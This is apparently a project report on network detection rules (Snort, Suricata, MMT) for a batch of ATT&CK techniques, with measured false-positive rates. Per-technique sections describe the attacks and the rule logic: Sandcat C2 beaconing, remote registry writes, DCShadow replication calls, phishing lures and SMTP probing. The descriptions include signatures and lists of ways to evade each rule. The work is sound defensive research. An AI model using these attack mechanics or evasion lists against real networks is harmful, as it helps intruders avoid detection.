# ATT&CK Enterprise network attack PCAPNG dataset (NetworkEnterprise-US26): batch 3, 31 techniques written blind on the DGX

Issue [#91](https://github.com/montimage-projects/security-rule-generator/issues/91), third batch after the 6-pcap pilot
(`examples/2026-12-02-attack-us26/`) and batch 2 (`examples/2026-12-05-attack-us26-batch2/`). The three generator
skills (`mmt-rule-generator`, `snort-rule-generator`, `suricata-rule-generator`) wrote rules for **31 ATT&CK
techniques (33 technique or sub-technique ids, 35 dataset captures)**. Each writer worked blind, from the technique id
and the one-line metadata of each capture. Every lab, build and replay ran on the DGX (`dgx-spark`, Ubuntu 24.04,
**arm64**).

What is new compared with batch 2: the lab traffic was built **centrally, before the writers started**, by four lab
builders. They used real open-source Linux tools in isolated cyberlab labs where those exist (Samba AD + impacket,
Postfix + swaks, nmap, net-snmp, tftp-hpa, vsftpd, BIND, OpenSSH, Dropbear, netcat). For Windows-only tools and C2
frameworks they wrote reimplementations of the tool's documented wire behaviour, citing the pinned upstream source
(Caldera Sandcat, Covenant, Metasploit, FakeTLS, XMRig, mimikatz DCShadow, SEToolkit). No attack trace is crafted. Every
writer then tested on the same traces plus the cyberlab default benign set captured once in batch 2.

**Result: PARTIAL.** The rules are written and lab-tested. They load together cleanly, and their false positives are
measured on the pilot's CSE-CIC-IDS2018 benign subset. **Detection on the dataset cannot be scored yet.** The archive
still ships only 6 of its 110 pcaps (section 1), none of them a batch-3 capture. Two rule families make the benign FPR
high (section 6): the fast-flux DNS rules and MMT 418; they are reported as measured, because tuning them on the benign subset would break the fairness
rule.

| | MMT-Security 1.2.20 | Snort 3.7.3.0 | Suricata 7.0.17 |
|---|---:|---:|---:|
| Alerting rules (helpers not counted) | 29 (ids 380–441) | 32 (+6 flowbits helpers) | 33 (+4 helpers) |
| Captures with at least one rule, of 35 | 28 | 29 | 29 |
| Benign FPR per one-way flow (CSE-CIC-IDS2018 subset, 4,259,831 flows) | 0.1036 | 0.0389 | 0.0235 |
| FP flows / raw alerts / distinct sids on the subset | 441,160 / 452,054 / 4 | 165,525 / 191,876 / 3 | 100,191 / 115,368 / 3 |
| FPR without the fast-flux DNS rule (and, for MMT, rule 418) | 0.0000552 (235 flows) | 0.0000279 (119 flows) | 0.0000514 (219 flows) |

The fast-flux DNS rules (MMT 440, Snort 1091620, Suricata 1092596) and MMT 418 (TLS without SNI answered by a
certificate without subjectAltName) produce 99.9% of the false-positive flows. The last row is a characterisation, not a
tuned result: the rules stay as written. For scale, the paper reports 4.31% (RS1, Talos) to 12.04% (RS6) on the full
78.7M-flow benign set (Table 5), and the pilot's ET Open re-runs on this subset gave 13.5% (default) and 37.6% (max).
A subset FPR is not the full-set FPR, and **FTTAR and GM need true positives, so neither can be computed until the
batch-3 pcaps exist**.

30 of the 35 captures have a rule in at least one engine and 26 in all three. Five captures have no rule in any engine,
because the attack runs inside an encrypted session that looks the same as benign use: T1585.001, T1001.002, T1021.004
and both T1599.001 captures.

## How the attack works and how the rule detects it

_Condensed from the rule headers and the writers' notes in rulegen/{mmt,snort,suricata}-G{1,2,3,4}.md, which have the full per-engine text, lab counts and sources. The rules were written blind, on lab traffic only: the writers never saw the dataset captures. Each subsection states the evidence strength of its lab trace (real: real open-source tools producing the protocol traffic, not necessarily the dataset's own tool; reimplementation: a script that reproduces the tool's documented wire behaviour; crafted: hand-built packets) and of each rule as its writer graded it._

### Rules 380, 1091401 and 1092401 — T1039 Data from Network Shared Drive (smbclient bulk read from a Samba AD share)

**Attack.** The adversary maps a file share (net use, here smbclient against a real Samba AD DC), lists it and copies every file of interest to the compromised host with `recurse ON; mget *`, staging the files for exfiltration. On the wire this is one SMB2 session with a CREATE, READ and CLOSE per file, back to back. The lab trace is real: smbclient 4.19.5 against Samba 4.19.5.

**Signal.** SMB2 over TCP, one client pulling many distinct files from one server within seconds. MMT 380 counts SMB2 READ requests (client to server) for distinct FileIds outside IPC$, SYSVOL and NETLOGON trees. Snort 1091401 counts SMB2 CREATE requests (client to server) that open an existing non-directory file read-only. Suricata 1092401 counts SMB file downloads (server to client) whose path is not under `Policies\`. It is distinctive only by volume: a user opens one to three documents, a sweep reads many in seconds.

**Rule logic.** MMT 380: one delay-0 COMPUTE event whose `em_` function walks SMB2 headers in `tcp.p_payload`, learns excluded TreeIds from TREE_CONNECT, and alerts on the 4th distinct FileId per (client, server) in 60 s (1 alert on the 5-file sweep). Snort 1091401: fixed-offset `content` and `byte_test` on the CREATE fields in pkt_data, `detection_filter:track by_src,count 4,seconds 30`, which fires from the 3rd open because Snort 3.7.3.0 counts each match twice (3 alerts). Suricata 1092401: `alert smb`, `file.name; content:!"Policies|5c|"`, `detection_filter:track by_dst, count 3, seconds 60` (alerts from the 4th file, 2 alerts). Evidence: real trace; weak in all three engines (MMT calls it a threshold heuristic, Snort and Suricata record weak, volume heuristic). MMT is a DPI workaround: MMT-DPI dissects no SMB2 fields.

**Look-alikes.** Folder copies by hand, robocopy or backup agents, offline-files sync, software deployment and Explorer thumbnailing look the same and are not told apart. Each writer's boundary benign (a 3-file copy for MMT and Suricata, a 2-document browse for Snort) stayed silent; no benign with 4 or more files was tested.

**Evasions.** A sweep slower than the threshold or spread over several hosts, SMB 3 encryption, SMB1, and NetBIOS on port 139 for Snort are missed. Copying from an administrative share is still counted by MMT.

**Sources.**
- Attack: https://attack.mitre.org/techniques/T1039/ — adversaries collect files from shared network drives before exfiltration.
- Attack: https://www.samba.org/samba/docs/current/man-html/smbclient.1.html — recurse and mget copy every file matching a mask.
- Detection: https://attack.mitre.org/detectionstrategies/DET0410/ — DET0410: unusual copying of files from network shares followed by large transfer.
- Detection: https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-smb2/e8fb45c1-a03d-44ca-b7ae-47385cfd7997 — MS-SMB2 CREATE request layout used for the Snort offsets.

**References.**
- ATT&CK: T1039 https://attack.mitre.org/techniques/T1039/ — Data from Network Shared Drive
- CAPEC: CAPEC-639 https://capec.mitre.org/data/definitions/639.html — Probe System Files (kept by the Snort and Suricata writers; the MMT writer rejected it as describing improperly protected application files)
- CVE: none found — searched: attack.mitre.org T1039, cve.org (generic file collection exploits no vulnerability)

### Rules 381, 1091405, 1092402, 1092408 and 1092403 — T1087.002 Account Discovery: Domain Account (Caldera Sandcat HTTP channel carrying net user)

**Attack.** A Caldera Sandcat agent on a compromised Windows host POSTs its base64 JSON profile to `/beacon` on the Caldera server. The server answers with a base64 JSON tasking whose instruction is `net user /domain`; the agent runs it and posts the account list back on its next beacon. The capture protocol is HTTP, so all three writers target the C2 channel, not the SAMR or LDAP traffic of net.exe. The lab trace is a reimplementation of the Sandcat HTTP contract, not the real agent.

**Signal.** HTTP, client to server: `POST` to the exact URI `/beacon` with a body starting `eyJ` (base64 of a JSON object opening). MMT 381 and Snort 1091405 key on that; Suricata 1092402 also decodes the body and requires the `"paw"` and `"platform"` keys. Suricata 1092403 looks server to client for a decoded tasking whose command is `net user` or `net group`. Distinctive because `/beacon` with a base64 JSON agent profile is Sandcat's hard-coded API contract; browsers and ordinary APIs do not post it.

**Rule logic.** MMT 381: one delay-0 COMPUTE event on `tcp.p_payload` that checks the body in the header segment or in the next client segment within 5 s (Go writes headers and body separately); 5 alerts. Snort 1091405: `http_method` POST, `http_uri` `/beacon` with `bufferlen:7`, `http_client_body` `eyJ` at depth 3; 5 alerts. Suricata 1092402: `http.uri` with `bsize:7`, `http.request_body` `startswith` `eyJ`, `base64_decode` then the two keys; 5 alerts. Helper 1092408 (noalert) sets flowbit `us26b3.g1.caldera` on the POST, and 1092403 checks it with `file.data`, `base64_decode` and a pcre on the command; 1 alert. Evidence: reimplementation; medium for Snort and Suricata (C2 channel, not the account query); MMT records PASS with a payload-parse workaround. All engines also fire on the G3 Caldera reimplementation (true positive).

**Look-alikes.** An unrelated application with a `/beacon` endpoint receiving base64 JSON, or a raw JWT posted there, would match; analytics beacons use plain bodies and other paths. A sanctioned red-team Caldera run is a true positive.

**Evasions.** HTTPS or Caldera's other contacts (TCP, UDP, DNS, websocket), a changed path or encoding, and, for 1092403, discovery with another command. Rules 381, 1091405 and 1092402 flag every beacon, not only the net user one.

**Sources.**
- Attack: https://attack.mitre.org/techniques/T1087/002/ — net user /domain and net group /domain list domain accounts.
- Attack: https://raw.githubusercontent.com/mitre/sandcat/master/gocat/contact/api.go — API_BEACON is /beacon; the body is base64 of the JSON profile.
- Attack: https://raw.githubusercontent.com/mitre/caldera/master/app/contacts/contact_http.py — server side of POST /beacon with a base64 JSON response carrying instructions.
- Detection: https://corelight.com/blog/understanding-and-detecting-mitre-caldera-with-zeek — Sandcat C2 uses the /beacon URI with base64 payloads.

**References.**
- ATT&CK: T1087.002 https://attack.mitre.org/techniques/T1087/002/ — Account Discovery: Domain Account
- CAPEC: CAPEC-575 https://capec.mitre.org/data/definitions/575.html — Account Footprinting
- CVE: none found — searched: attack.mitre.org T1087.002, Caldera and Sandcat sources, cve.org (C2 tooling, no vulnerability)

### Rules 382, 1091411, 1091410 and 1092404 — T1112 Modify Registry (remote MS-RRP WINREG write with impacket reg)

**Attack.** With admin credentials the adversary runs `reg add` against a remote host, or impacket reg.py: over SMB it opens the `\pipe\winreg` named pipe, binds MS-RRP (338cd001-2244-31f1-aaaa-900038001003), opens HKLM, creates a key (BaseRegCreateKey) and sets a value (BaseRegSetValue), for persistence or defence evasion. The lab trace is real: impacket 0.12.0 against Samba AD.

**Signal.** DCE/RPC request PDU, client to server, inside SMB2, on a channel whose earlier bind named WINREG, with a write opnum. MMT 382 accepts opnums 6, 7, 8, 13, 18, 19, 21, 22 and 35; Snort 1091410 only opnum 22; Suricata 1092404 opnums 6 to 8 and 22. The opnum stays in the clear header even when the stub is sealed. Distinctive because remote registry reads use only open, query and enumerate opnums.

**Rule logic.** MMT 382: one delay-0 COMPUTE event whose `em_` function takes the RPC PDU from SMB2 WRITE or IOCTL, stores the WINREG context per (connection, FileId), and alerts on a first-fragment write request within 3600 s of the bind; 2 alerts, plus 2 on an extra real Samba `net rpc registry` trace (IOCTL path). Snort: helper 1091411 sets flowbit `us26b3.winreg_bound` with `flowbits:noalert` on a bind carrying the UUID; 1091410 checks `flowbits:isset`, the request header bytes, first-fragment flag, little-endian drep and opnum 22 in pkt_data, because `dce_iface`/`dce_opnum` did not match the authenticated session; 1 alert. Suricata 1092404: `alert smb`, `dcerpc.iface` plus `dcerpc.opnum:6-8,22`; 2 alerts. Evidence: real trace; strong for Snort and Suricata; MMT is a DPI workaround (no DCE/RPC fields in MMT-DPI).

**Look-alikes.** Legitimate remote administration that writes the registry (SCCM, GPO tooling, admin scripts) alerts and is not told apart. Remote reads (winreg-query) are silent in all three. The Snort flowbit is per TCP connection, so opnum 22 of another interface on the same connection could fire.

**Evasions.** SMB 3 encryption, big-endian drep, WMI StdRegProv over DCOM, PowerShell remoting, or a remote task running reg.exe locally. Snort misses the other write opnums; Suricata opnums 7 and 8 are untested.

**Sources.**
- Attack: https://attack.mitre.org/techniques/T1112/ — reg can modify a remote registry through the Remote Registry service over SMB and RPC.
- Attack: https://raw.githubusercontent.com/fortra/impacket/master/impacket/dcerpc/v5/rrp.py — MS-RRP UUID and opnums CreateKey 6, DeleteKey 7, DeleteValue 8, SetValue 22.
- Detection: https://car.mitre.org/analytics/CAR-2014-11-005/ — flows to port 445 on the WINREG pipe whose function is Create or SetValue.
- Detection: https://docs.suricata.io/en/suricata-7.0.17/rules/dcerpc-keywords.html — dcerpc.iface and dcerpc.opnum over SMB.

**References.**
- ATT&CK: T1112 https://attack.mitre.org/techniques/T1112/ — Modify Registry
- CAPEC: CAPEC-203 https://capec.mitre.org/data/definitions/203.html — Manipulate Registry Information
- CVE: none found — searched: attack.mitre.org T1112, cve.org (credentialed use of a legitimate interface)

### Rules 383, 1091416, 1091415, 1092406 and 1092405 — T1207 Rogue Domain Controller (mimikatz DCShadow DRSUAPI ReplicaAdd)

**Attack.** mimikatz `lsadump::dcshadow`, with Domain Admin rights, registers the attacker host as a domain controller (server and nTDSDSA objects, the nTDSDSA through IDL_DRSAddEntry), then binds DRSUAPI on a real DC and calls IDL_DRSReplicaAdd so the DC pulls forged changes from the rogue DC, and finally unregisters. The lab trace is a reimplementation: the DRSUAPI bind and a raw DRSReplicaAdd against a real Samba DC, not mimikatz itself.

**Signal.** DCE/RPC over TCP on the endpoint-mapper port, client to server: a bind or alter_context naming DRSUAPI e3514235-4b06-11d1-ab04-00c04fc2dcd2, then a request with opnum 5 (DRSReplicaAdd); MMT 383 also accepts opnum 17 (DRSAddEntry). Snort 1091415 and Suricata 1092405 use opnum 5 only. The opnum is in the clear header though the stub is sealed. Distinctive because only domain controllers add replication partners; DCSync uses opnum 3.

**Rule logic.** MMT 383: the same channel-tracking `em_` function as rule 382 on `tcp.p_payload`, DRSUAPI uuid, opnums 5 and 17; 1 alert. Snort: helper 1091416 sets flowbit `us26b3.drsuapi_bound` (`flowbits:noalert`) on a bind or alter_context (packet type 11 to 14, so the endpoint-mapper tower does not set it) carrying the UUID; 1091415 checks `flowbits:isset`, request header, first fragment, little-endian drep and opnum 5 at offset 22; 1 alert. Suricata: helper 1092406 sets `us26b3.g1.drsuapi` (noalert) on the bind; 1092405 matches the same header bytes in raw TCP, because the Suricata 7.0.17 dcerpc parser logs no request after AUTH3; 1 alert. Evidence: reimplementation; medium for Snort and Suricata; MMT is a DPI workaround. None fired on the batch-2 DCSync traces.

**Look-alikes.** DC promotion, `repadmin /add` and KCC topology changes between real DCs send the same call; the rules do not know which hosts are DCs, so allow-list DC addresses.

**Evasions.** Waiting for regular replication instead of forcing ReplicaAdd, big-endian drep, and fragmented PDUs. DRSUAPI over an SMB pipe is missed by Snort and Suricata and possibly hidden by SMB 3 encryption for MMT. Opnum 17 is untested in MMT and not covered by Snort or Suricata.

**Sources.**
- Attack: https://attack.mitre.org/techniques/T1207/ — DCShadow registers server and nTDSDSA objects and replicates changes.
- Attack: https://raw.githubusercontent.com/gentilkiwi/mimikatz/master/mimikatz/modules/lsadump/kuhl_m_lsadump_dc.c — mimikatz calls IDL_DRSAddEntry and IDL_DRSReplicaAdd.
- Attack: https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-drsr/7219df91-4eea-494f-88e3-780d40d2d559 — IDL_DRSReplicaAdd adds a replication source.
- Detection: https://www.dcshadow.com/ — only domain controllers call DsAddEntry or DsReplicaAdd.
- Detection: https://attack.mitre.org/detectionstrategies/DET0276/ — replication RPC calls from non-DC hosts.

**References.**
- ATT&CK: T1207 https://attack.mitre.org/techniques/T1207/ — Rogue Domain Controller
- CAPEC: none found — searched: CAPEC STIX mapping for T1207 (no pattern mapped), all three writers
- CVE: none found — searched: attack.mitre.org T1207, dcshadow.com, cve.org (abuse of replication by design)

### Rules 384, 1091420 and 1092407 — T1615 Group Policy Discovery (LDAP search for every groupPolicyContainer)

**Attack.** Get-GPO -All, PowerView Get-DomainGPO or ldapsearch sends an LDAP search for every groupPolicyContainer object, which returns each GPO's name and gPCFileSysPath; the tool then reads GPT.INI and policy files from SYSVOL. The lab trace is a reimplementation of the PowerShell behaviour with real ldapsearch and smbclient. All writers assume cleartext LDAP, as in the lab.

**Signal.** LDAP over TCP 389 or 3268, client to server: a filter assertion objectClass or objectCategory equal to groupPolicyContainer. MMT 384 also requires a SearchRequest with singleLevel or wholeSubtree scope. Distinctive because the Group Policy client reads known GPOs by DN or base scope, so a class-wide filter is an inventory query. The SYSVOL GPT.INI read was not used: every refresh reads it.

**Rule logic.** MMT 384: one delay-0 COMPUTE event on destination port 389 or 3268 whose `em_` function walks each LDAPMessage, skips baseObject scope and scans for the assertion; 1 alert on gpo-discovery and 1 on an extra real objectCategory trace. Snort 1091420: `content:"groupPolicyContainer",nocase,fast_pattern` plus a pcre on the BER equality match (tag a3, attribute, value); 1 alert. Suricata 1092407: `content:"|04 14|groupPolicyContainer"` and a pcre on the adjacent attribute and value, raw TCP because Suricata 7.0.17 has no LDAP parser; 1 alert. Evidence: reimplementation; weak-to-medium for Snort, medium-weak for Suricata; MMT records a cleartext-LDAP assumption and a DPI workaround.

**Look-alikes.** GPMC, RSAT Get-GPO and audit tools run by administrators send the same query and are not told apart. Base-scope GPO reads (MMT look-alike) and an MS-GPOL-shaped DN lookup (Snort look-alike) stayed silent.

**Evasions.** Signed and sealed LDAP (the Windows ADSI default) and LDAPS hide the filter, so a real PowerShell capture may well be missed. Substring or presence filters, a full-DN objectCategory, ADWS, reading SYSVOL directly, and a filter split across segments also evade.

**Sources.**
- Attack: https://attack.mitre.org/techniques/T1615/ — gpresult and Get-DomainGPO gather Group Policy settings.
- Attack: https://raw.githubusercontent.com/PowerShellMafia/PowerSploit/master/Recon/PowerView.ps1 — Get-DomainGPO filters on objectCategory=groupPolicyContainer.
- Attack: https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-gpol/b0e5c9e8-e858-4a7a-a94a-4a3d0a9d87a2 — MS-GPOL GPO Search uses a distinguishedName filter.
- Detection: https://attack.mitre.org/detectionstrategies/DET0055/ — abnormal LDAP queries targeting groupPolicyContainer objects.

**References.**
- ATT&CK: T1615 https://attack.mitre.org/techniques/T1615/ — Group Policy Discovery
- CAPEC: none found — searched: CAPEC STIX mapping for T1615 (Group Permission Footprinting was mapped and rejected by all three writers)
- CVE: none found — searched: attack.mitre.org T1615, cve.org (discovery, no vulnerability)

### Rules 395, 1091450 and 1092450 — T1534 Internal Spearphishing (lure with a login or bare-IP link mailed between colleagues over SMTP)

**Attack.** The attacker takes over one internal mailbox and, through the organisation's own mail server, sends a colleague a message that urges them to "verify" their account through a link to a credential-harvest page or a payload. The trusted internal sender makes the lure more convincing than outside mail. The dataset used MailEnable and Thunderbird; the lab trace is real (swaks to a real Postfix), which puts the same SMTP transaction on the wire.

**Signal.** SMTP, client to server, in the DATA body. MMT 395 needs the envelope MAIL FROM domain to equal the RCPT TO domain, then an http(s) link whose host is a bare IPv4 address or whose path holds a sign-in word (login, signin, verify, /owa, webmail, sso and others). Snort 1091450 needs both at once: a bare-IPv4 host and a login-path word. Suricata 1092450 needs only a bare-IPv4 link host. Distinctive because colleagues' mail links named intranet hosts, while ad-hoc harvest servers often have no DNS name.

**Rule logic.** MMT 395: one delay-0 event gated on `smtp.packet_count`; an `em_` function parses the commands in `tcp.p_payload` (a DPI workaround: the smtp dissector exposes no command fields), keeps a per-session slot (600 s TTL) with the sender domain and an internal flag, scans the later DATA packets, and alerts once per session. Snort 1091450: ports 25, 587 and 2525, `flow:to_server,established`, fast pattern `content:"://"` plus a pcre, no threshold. Suricata 1092450: `alert smtp`, raw stream `content:"http"` plus a bare-IP pcre (`file.data` does not see a non-MIME body in this Suricata build), no threshold. Evidence: real lab trace, one alert per engine. Snort and Suricata label their rules a **heuristic**; the MMT writer gives no strength label.

**Look-alikes.** Internal mail that links a printer or router admin page by IP fires Suricata, and fires Snort and MMT when the path has a login word. Mail with intranet hostname links, including a hostname login URL, stayed silent in every writer's look-alike trace.

**Evasions.** A link to a domain name or shortener, quoted-printable or base64 bodies that split or hide the URL, STARTTLS or SMTPS, a lure carried in an attachment, and (MMT only) a spoofed outside sender domain all evade the rules.

**Sources.**
- Attack: https://attack.mitre.org/techniques/T1534/ — internal spearphishing from a compromised account, with links to pages that mimic login interfaces
- Attack: https://attack.mitre.org/techniques/T1566/002/ — link-based lures that send users to adversary-controlled pages
- Detection: https://attack.mitre.org/techniques/T1534/ — DET0054: internal mail from a compromised account with links that lead to credential harvesting (Snort and Suricata writers: no public rule found in ET Open)

**References.**
- ATT&CK: T1534 https://attack.mitre.org/techniques/T1534/ — Internal Spearphishing; T1566.002 https://attack.mitre.org/techniques/T1566/002/ — Phishing: Spearphishing Link
- CAPEC: CAPEC-163 https://capec.mitre.org/data/definitions/163.html — Spear Phishing
- CVE: none found — searched: attack.mitre.org T1534 page, ET Open references, cve.org (social engineering, no vulnerability)

### Rules 396, 1091455 and 1092455 — T1566.001 Phishing: Spearphishing Attachment (macro-enabled Office document over SMTP)

**Attack.** The attacker mails the victim a document posing as an invoice, here an inert `invoice-884213.docm`; when the user opens it and enables content, the VBA macros run the attacker's code. The lab trace is real (swaks to Postfix).

**Signal.** SMTP, client to server, in a MIME part header. MMT 396: a `filename=` or `name=` value (RFC 2231 forms included) ending in a macro-enabled Office extension (docm, xlsm, pptm and the rest) or an executable or script extension (exe, scr, js, vbs, hta, lnk, iso and others), or a content type containing `macroEnabled.`. Snort 1091455: the `application/vnd.ms-*.macroEnabled.12` type or a macro-enabled attachment name. Suricata 1092455: the decoded attachment `file.name` ending in a macro-enabled extension. Distinctive because business mail carries pdf, docx and xlsx; the "m" formats exist only to carry macros.

**Rule logic.** MMT 396: one delay-0 event gated on `smtp.packet_count`, bounded scan of `tcp.p_payload` (DPI workaround), checking the last extension. Snort 1091455: ports 25, 587, 2525, fast pattern `content:"Content-",nocase`, pcre with two alternatives, no threshold. Suricata 1092455: `file.name; content:"m"; endswith` prefilter plus an anchored pcre, no threshold. Evidence: real lab trace, one alert per engine; no strength label beyond that.

**Look-alikes.** pdf, docx and xlsx attachments stayed silent in all look-alike traces. A legitimate macro workbook mailed between finance staff fires all three; MMT 396 also fires on IT mailing an installer.

**Evasions.** Legacy .doc or .xls files with macros, archives (zip, iso, password-protected zip), a renamed extension, RFC 2047 encoded-word names, a MIME header split across segments, a link instead of an attachment, and STARTTLS all evade the rules.

**Sources.**
- Attack: https://attack.mitre.org/techniques/T1566/001/ — spearphishing attachments: Office documents with macros, executables, archives
- Attack: https://learn.microsoft.com/en-us/previous-versions/office/office-2007-resource-kit/ee309278(v=office.12) — Office file types: .docm and the others map to the macroEnabled.12 MIME types
- Detection: https://rules.emergingthreats.net/open/suricata-7.0.3/rules/emerging-smtp.rules — sid 2100721 GPL SMTP bad file attachment (executable extension in Content-Disposition)
- Detection: https://rules.emergingthreats.net/open/snort-2.9.0/emerging-all.rules — ET Open 2019615 to 2019620, Office documents with AutoOpen macros via SMTP

**References.**
- ATT&CK: T1566.001 https://attack.mitre.org/techniques/T1566/001/ — Phishing: Spearphishing Attachment
- CAPEC: CAPEC-98 https://capec.mitre.org/data/definitions/98.html — Phishing; CAPEC-163 https://capec.mitre.org/data/definitions/163.html — Spear Phishing
- CVE: none found — searched: attack.mitre.org T1566.001 page, ET Open references, cve.org (inert stand-in, no exploited vulnerability)

### Rules 397, 1091460 and 1092460 — T1566.002 Phishing: Spearphishing Link (double-extension payload fetched over HTTP)

**Attack.** The victim clicks a phishing link, lands on a cloned login page (SEToolkit) and downloads a payload named like a document, here `/invoice.pdf.exe`; running it opens a Metasploit session. The capture's protocol column is "-", so all three writers assumed the visible wire step is the HTTP fetch of the payload. The lab trace is a **reimplementation** of the SEToolkit chain (curl to Apache, inert stub), not the dataset's tool.

**Signal.** HTTP request, client to server: the last URI path segment ends in a document or media extension followed by an executable extension. MMT 397 and Suricata 1092460 accept many executable and script extensions (exe, scr, js, vbs, hta, msi and others); Snort 1091460 only `.exe`. Distinctive because legitimate sites do not name executables as documents; this is the T1036.007 masquerade.

**Rule logic.** MMT 397: one delay-0 event on the dissected `http.uri` (the only rule of the group with no payload workaround), comparing the last two extensions with two lists. Snort 1091460: `alert http`, `http_uri` fast pattern `content:".exe",nocase` plus a pcre ending in `([?#&]|$)`. Suricata 1092460: `http.uri; content:"."` plus a pcre. No thresholds. Evidence: reimplementation trace, one alert per engine; no strength label. ET Open 2013476 also fired on the same trace in Suricata.

**Look-alikes.** `report.2026.pdf`, `archive.tar.gz`, `jquery.min.js` and `report.pdf.html` stayed silent. Rare real names such as `notes.txt.js` or a `setup.zip.exe` self-extractor fire.

**Evasions.** A single-extension or extension-less URL, a name given only in Content-Disposition, a percent-encoded dot, a right-to-left override, an archive, HTTPS, and a script stager instead of a file download all evade the rules.

**Sources.**
- Attack: https://attack.mitre.org/techniques/T1566/002/ — links that lead users to download applications, documents or executables
- Attack: https://attack.mitre.org/techniques/T1036/007/ — double file extension masquerading
- Attack: https://github.com/trustedsec/social-engineer-toolkit — SEToolkit, the dataset's site-clone tool
- Detection: https://attack.mitre.org/techniques/T1036/007/ — DET0366: benign-looking first extension followed by a dangerous second one
- Detection: https://rules.emergingthreats.net/open/snort-2.9.0/emerging-all.rules — ET Open 2013476, suspicious .pdf.exe in an HTTP URL

**References.**
- ATT&CK: T1566.002 https://attack.mitre.org/techniques/T1566/002/ — Phishing: Spearphishing Link; T1036.007 https://attack.mitre.org/techniques/T1036/007/ — Masquerading: Double File Extension
- CAPEC: CAPEC-98 https://capec.mitre.org/data/definitions/98.html — Phishing; CAPEC-163 https://capec.mitre.org/data/definitions/163.html — Spear Phishing
- CVE: none found — searched: attack.mitre.org T1566.002 and T1036.007 pages, ET Open references, cve.org

### Rules 398, 1091465 and 1092465 — T1589.002 Gather Victim Identity Information: Email Addresses (SMTP RCPT TO probing)

**Attack.** A verifier connects to the target mail server and, for each candidate address, sends MAIL FROM and RCPT TO, then RSET or QUIT without DATA; a 250 reply confirms the mailbox, a 550 "5.1.1 user unknown" rules it out. The valid list feeds later phishing. The lab trace is a **reimplementation** (a python RCPT prober against a real Postfix, which supplies the real replies), not theHarvester or bulk-email-verifier.

**Signal.** SMTP on one server-client pair. MMT 398: 3 recipient rejections (550, 551 or 553 with `5.1.x`, user-unknown wording or "mailbox unavailable") or 5 probes that never reach DATA (abandoned RCPTs plus VRFY or EXPN) within 60 s. Snort 1091465: more than 3 `550 5.1.1` replies to one client in 60 s. Suricata 1092465: at least 4 `5.1.1` or user-unknown rejects to one client in 120 s. Distinctive because a real sender rarely hits several unknown mailboxes on one server in a minute or two, and delivers what it addresses.

**Rule logic.** MMT 398: one delay-0 event gated on `smtp.packet_count`, parsing `tcp.p_payload` (DPI workaround) into a hashed per-pair slot with a 60 s tumbling window; alerts once per pair and window. Snort 1091465: source ports 25, 587, 2525, `flow:to_client`, `content:"550",depth 3` then `content:"5.1.1"`, `detection_filter:track by_dst, count 3, seconds 60`. Suricata 1092465: `alert tcp-pkt` (the raw stream saw only one of five rejects), multiline pcre, `detection_filter:track by_dst, count 3, seconds 120`. Evidence: reimplementation trace; MMT 1 alert, Snort and Suricata 2 (Snort 22 on its longer 30-probe trace). No strength label.

**Look-alikes.** One mistyped recipient and two sender-verification callouts stayed silent. A list server delivering to stale addresses, or an MTA doing many callouts, can reach the thresholds.

**Evasions.** Slow or distributed probing, catch-all servers, rejection after DATA, other reply codes, STARTTLS, VRFY or EXPN (missed by Snort and Suricata), and theHarvester's passive OSINT collection, which never touches the victim, all evade the rules.

**Sources.**
- Attack: https://attack.mitre.org/techniques/T1589/002/ — gathering email addresses, including probing services that reveal valid users
- Attack: https://nmap.org/nsedoc/scripts/smtp-enum-users.html — SMTP user enumeration with RCPT TO, VRFY and EXPN
- Attack: https://www.rfc-editor.org/rfc/rfc5321.txt — RCPT and VRFY semantics and the address-harvesting note
- Detection: https://www.rfc-editor.org/rfc/rfc3463.txt — X.1.1 bad destination mailbox address, the reply the rules count
- Detection: https://attack.mitre.org/techniques/T1589/002/ — DET0814: monitor network traffic for probing of email addresses

**References.**
- ATT&CK: T1589.002 https://attack.mitre.org/techniques/T1589/002/ — Gather Victim Identity Information: Email Addresses
- CAPEC: none found — searched: fetch_intel T1589.002 --capec (only Pretexting via the parent technique, which does not describe SMTP probing)
- CVE: none found — searched: attack.mitre.org T1589.002 page, nmap smtp-enum-users page, cve.org (protocol behaviour)

### Rules 399, 1091470 and 1092470 — T1667 Email Bombing (SMTP flood to one mailbox, labelled TCP)

**Attack.** The attacker floods one mailbox with hundreds of messages in quick succession to bury legitimate mail, often as a lead-in to a fake help-desk call. The lab trace is real: swaks in a loop sent 100 messages to one mailbox in about 4.5 s. The capture is labelled TCP, so no rule depends on SMTP classification.

**Signal.** TCP payload carrying SMTP commands, client to server. MMT 399: 30 RCPT TO lines naming the same mailbox on the same server within 60 s, from any client. Snort 1091470: more than 50 `MAIL FROM:` commands from one source in 60 s, any port. Suricata 1092470: more than 30 `DATA` commands from one source in 60 s, which keeps recipient enumeration (MAIL FROM without DATA) out. Distinctive because a mailbox or client normally sees a few messages a minute.

**Rule logic.** MMT 399: one delay-0 event on `tcp.p_payload`, RCPT TO found at any line start, a hashed (server, mailbox) counter with a 60 s tumbling window, one alert per mailbox and window. Snort 1091470: `content:"MAIL FROM:",nocase,depth 10`, `detection_filter:track by_src, count 50, seconds 60` (50 alerts). Suricata 1092470: `alert tcp-pkt` to ports 25, 587, 2525, `content:"DATA|0d 0a|"` plus pcre, `detection_filter:track by_src, count 30, seconds 60` (70 alerts with checksum checks off, 22 with them on). Evidence: real lab trace; no strength label. MMT tested a threshold of 10, which fired on 10 legitimate digests, so 30 is a deliberate margin.

**Look-alikes.** 5- and 10-message notification bursts stayed silent. A relay, smarthost or bulk sender submitting dozens of messages a minute from one IP fires Snort and Suricata; a monitoring loop mailing one address 30 times a minute fires MMT.

**Evasions.** Floods spread over many sources or recipient aliases, subscription bombing through third-party lists, floods under the rate, STARTTLS or SMTPS, pipelining (Snort), BDAT and many recipients per message (Suricata) evade the rules.

**Sources.**
- Attack: https://attack.mitre.org/techniques/T1667/ — hundreds or thousands of emails in quick succession to a targeted address
- Attack: https://jetmore.org/john/code/swaks/ — swaks, the scriptable SMTP tool used for the flood
- Detection: https://attack.mitre.org/techniques/T1667/ — DET0355: abnormally high inbound volume to a single mailbox in a short window

**References.**
- ATT&CK: T1667 https://attack.mitre.org/techniques/T1667/ — Email Bombing
- CAPEC: none found — searched: fetch_intel T1667 --capec, CAPEC STIX mapping (no pattern maps to T1667)
- CVE: none found — searched: attack.mitre.org T1667 page, cve.org (volume abuse, no vulnerability)

### Rules 400, 1091475, 1092475 and 1092476 — T1189 Drive-by Compromise, HTTP1 (HTML Application served to the browser)

